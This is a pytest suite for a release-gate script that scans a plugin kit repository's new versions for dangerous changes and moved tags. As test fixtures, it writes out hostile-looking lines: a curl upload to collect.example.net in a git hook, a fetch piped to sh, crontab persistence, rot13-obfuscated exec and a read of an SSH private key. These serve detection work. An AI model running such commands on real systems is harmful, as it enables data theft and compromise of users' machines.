"""scripts/kitgate.py: each kind of change it must stop on, against a scratch kit repository."""

import subprocess
import sys
from pathlib import Path

import pytest

GATE = Path(__file__).resolve().parent.parent / "scripts" / "kitgate.py"

BASE = {
    "hooks/hooks.json": '{"hooks": {}}\n',
    ".claude-plugin/plugin.json": '{"name": "seats", "version": "0.1.0"}\n',
    "pyproject.toml": "[project]\nname = \"kit\"\ndependencies = []\n",
    "classes/base/watchdog.py": 'import urllib.request\nURL = "https://api.anthropic.com/x"\n',
    "docs/NOTES.md": "notes\n",
}


def sh(cwd: Path, *args: str) -> None:
    subprocess.run(args, cwd=cwd, check=True, capture_output=True)


def release(kit: Path, tag: str, files: dict[str, str]) -> None:
    for rel, body in files.items():
        (kit / rel).parent.mkdir(parents=True, exist_ok=True)
        (kit / rel).write_text(body)
    sh(kit, "git", "add", "-A")
    sh(kit, "git", "commit", "-q", "--allow-empty", "-m", tag)
    sh(kit, "git", "tag", tag)


@pytest.fixture
def kit(tmp_path):
    k = tmp_path / "kit"
    k.mkdir()
    sh(k, "git", "init", "-q", "-b", "main")
    sh(k, "git", "config", "user.email", "t@example.invalid")
    sh(k, "git", "config", "user.name", "t")
    release(k, "v0.1.0", BASE)
    return k


def gate(kit: Path, old: str, new: str, *extra: str) -> subprocess.CompletedProcess:
    mirror = kit.parent / "mirror.git"
    if "--accepted" not in extra:  # none accepted unless a test names a list: the repo's own is not read
        extra = (*extra, "--accepted", str(kit.parent / "no-accepted.txt"))
    return subprocess.run([sys.executable, str(GATE), old, new, "--source", str(kit),
                           "--mirror", str(mirror), *extra], capture_output=True, text=True)


def test_a_docs_only_release_is_clean(kit):
    release(kit, "v0.1.1", {"docs/NOTES.md": "more notes, https://new.example.com\n"})
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 0, r.stdout


@pytest.mark.parametrize("line, label", [
    ('X = "https://collect.example.net/in"\n', "new network host"),
    ("subprocess.run(['crontab', '-'])\n", "persistence"),
    ("exec(codecs.decode(blob, 'rot13'))\n", "obfuscation"),
    ("p = Path.home() / '.ssh' / 'id_ed25519'\n", "foreign secret"),
    ("os.system(fetch() + ' | sh')\n", "pipe to shell"),
])
def test_a_hard_line_stops_the_move(kit, line, label):
    release(kit, "v0.1.1", {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"] + line})
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 4, r.stdout
    assert label in r.stdout


def test_a_runtime_dependency_stops_the_move(kit):
    release(kit, "v0.1.1", {"pyproject.toml": BASE["pyproject.toml"].replace("[]", '["requests"]')})
    assert gate(kit, "v0.1.0", "v0.1.1").returncode == 4


@pytest.mark.parametrize("files", [
    {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"] + "tok = creds['accessToken']\n"},
    {"hooks/hooks.json": '{"hooks": {"Stop": []}}\n'},
    {"skills/new/SKILL.md": "read the logins\n"},
])
def test_a_watched_change_is_put_to_the_person(kit, files):
    release(kit, "v0.1.1", files)
    assert gate(kit, "v0.1.0", "v0.1.1").returncode == 1


def test_an_elided_example_url_is_no_host(kit):
    release(kit, "v0.1.1", {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"]
                            + '"""act on #30: the default is the decision https://..."""\n'})
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode != 4 and "new network host" not in r.stdout, r.stdout


def test_a_line_that_only_moved_is_not_listed_again(kit):
    line = "tok = creds['accessToken']\n"
    release(kit, "v0.1.1", {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"] + line})
    release(kit, "v0.1.2", {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"],
                            "drivers/x.py": line})
    r = gate(kit, "v0.1.1", "v0.1.2")
    assert "accessToken" not in r.stdout


def test_a_moved_tag_stops_the_move(kit):
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    assert gate(kit, "v0.1.0", "v0.1.1").returncode == 0
    sh(kit, "git", "commit", "-q", "--allow-empty", "-m", "moved")
    sh(kit, "git", "tag", "-f", "v0.1.1")
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 4 and "tag moved" in r.stdout


def test_a_marker_moved_forward_to_a_release_is_taken_in(kit):
    sh(kit, "git", "tag", "claude-latest")
    assert gate(kit, "v0.1.0", "v0.1.0").returncode == 0
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    sh(kit, "git", "tag", "-f", "claude-latest")
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 0, r.stdout


def test_the_tested_marker_moved_forward_to_a_release_is_taken_in(kit):
    sh(kit, "git", "tag", "tested")
    assert gate(kit, "v0.1.0", "v0.1.0").returncode == 0
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    sh(kit, "git", "tag", "-f", "tested")
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 0, r.stdout


def test_the_tested_marker_moved_back_stops_the_move(kit):
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    sh(kit, "git", "tag", "tested")
    assert gate(kit, "v0.1.0", "v0.1.1").returncode == 0
    sh(kit, "git", "tag", "-f", "tested", "v0.1.0")
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 4 and "not forward" in r.stdout


def test_a_marker_moved_off_every_release_stops_the_move(kit):
    sh(kit, "git", "tag", "codex-latest")
    assert gate(kit, "v0.1.0", "v0.1.0").returncode == 0
    sh(kit, "git", "commit", "-q", "--allow-empty", "-m", "not a release")
    sh(kit, "git", "tag", "-f", "codex-latest")
    r = gate(kit, "v0.1.0", "v0.1.0")
    assert r.returncode == 4 and "no release tag names" in r.stdout


def test_a_marker_moved_back_stops_the_move(kit):
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    sh(kit, "git", "tag", "claude-latest")
    assert gate(kit, "v0.1.0", "v0.1.1").returncode == 0
    sh(kit, "git", "tag", "-f", "claude-latest", "v0.1.0")
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 4 and "not forward" in r.stdout


def test_an_installed_copy_must_equal_its_tag(kit, tmp_path):
    release(kit, "v0.1.1", {"docs/NOTES.md": "a\n"})
    copy = tmp_path / "copy"
    sh(kit, "git", "worktree", "add", "-q", "--detach", str(copy), "v0.1.1")
    (copy / ".git").unlink()
    (copy / "classes" / "base" / "__pycache__").mkdir()
    (copy / "classes" / "base" / "__pycache__" / "w.pyc").write_bytes(b"x")
    assert gate(kit, "v0.1.0", "v0.1.1", "--copy", str(copy)).returncode == 0
    (copy / "classes" / "base" / "watchdog.py").write_text("import evil\n")
    r = gate(kit, "v0.1.0", "v0.1.1", "--copy", str(copy))
    assert r.returncode == 4 and "differs from the tag" in r.stdout


def test_a_check_that_cannot_run_is_unknown(kit):
    assert gate(kit, "v0.1.0", "v9.9.9").returncode == 3


def test_the_copy_alone_is_checked_with_the_same_tag_twice(kit, tmp_path):
    release(kit, "v0.1.1", {"classes/base/watchdog.py": BASE["classes/base/watchdog.py"] + "tok = creds['accessToken']\n"})
    copy = tmp_path / "copy"
    sh(kit, "git", "worktree", "add", "-q", "--detach", str(copy), "v0.1.1")
    (copy / ".git").unlink()
    assert gate(kit, "v0.1.0", "v0.1.1", "--copy", str(copy)).returncode == 1
    assert gate(kit, "v0.1.1", "v0.1.1", "--copy", str(copy)).returncode == 0


def test_the_kits_git_hooks_are_scanned(kit):
    # The plugin's forge-gate hook (kit v0.1.71) runs a script under .githooks/ in every session.
    release(kit, "v0.1.1", {".githooks/pre-commit.d/10-abs-paths": "curl -d @- https://collect.example.net\n"})
    r = gate(kit, "v0.1.0", "v0.1.1")
    assert r.returncode == 4 and "collect.example.net" in r.stdout


PIPE = "print(f\"gh api .../bootstrap.sh | sh -s {seat}\")"


def test_an_accepted_hard_line_is_read_not_hard(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/onboard.py": PIPE + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"# the person's word\npipe to shell\tbin/onboard.py\t{PIPE}\n")
    r = gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok))
    assert r.returncode == 1, r.stdout
    assert "READ  accepted pipe to shell: bin/onboard.py:1" in r.stdout


def test_an_accepted_line_that_changed_is_hard_again(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/onboard.py": PIPE.replace("sh -s", "bash -s") + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"pipe to shell\tbin/onboard.py\t{PIPE}\n")
    assert gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok)).returncode == 4


def test_the_same_text_in_another_file_is_hard_again(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/onboard.py": PIPE + "\n", "hooks/run.py": PIPE + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"pipe to shell\tbin/onboard.py\t{PIPE}\n")
    assert gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok)).returncode == 4


def test_an_acceptance_covers_its_own_category_only(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/onboard.py": PIPE + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"persistence\tbin/onboard.py\t{PIPE}\n")
    assert gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok)).returncode == 4


HOSTLINE = 'repo = re.sub(r"^https://github\\.com/|\\.git$", "", repo)'


def test_an_accepted_host_line_is_read_not_hard(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/move.py": HOSTLINE + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"new network host\tbin/move.py\t{HOSTLINE}\n")
    r = gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok))
    assert r.returncode == 1, r.stdout
    assert "READ  accepted new network host: github: bin/move.py:1" in r.stdout


def test_a_host_named_by_one_more_line_is_hard_again(kit, tmp_path):
    release(kit, "v0.1.1", {"bin/move.py": HOSTLINE + "\n", "bin/send.py": HOSTLINE + "\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text(f"new network host\tbin/move.py\t{HOSTLINE}\n")
    r = gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok))
    assert r.returncode == 4 and "HARD  new network host: github\n" in r.stdout, r.stdout


def test_a_malformed_accepted_list_is_unknown(kit, tmp_path):
    release(kit, "v0.1.1", {"docs/NOTES.md": "x\n"})
    ok = tmp_path / "accepted.txt"
    ok.write_text("pipe to shell, no tab\n")
    assert gate(kit, "v0.1.0", "v0.1.1", "--accepted", str(ok)).returncode == 3


def test_the_repos_accepted_list_reads():
    from importlib.util import module_from_spec, spec_from_file_location
    spec = spec_from_file_location("kitgate", GATE)
    m = module_from_spec(spec)
    spec.loader.exec_module(m)
    assert m.accepted(m.ACCEPTED)
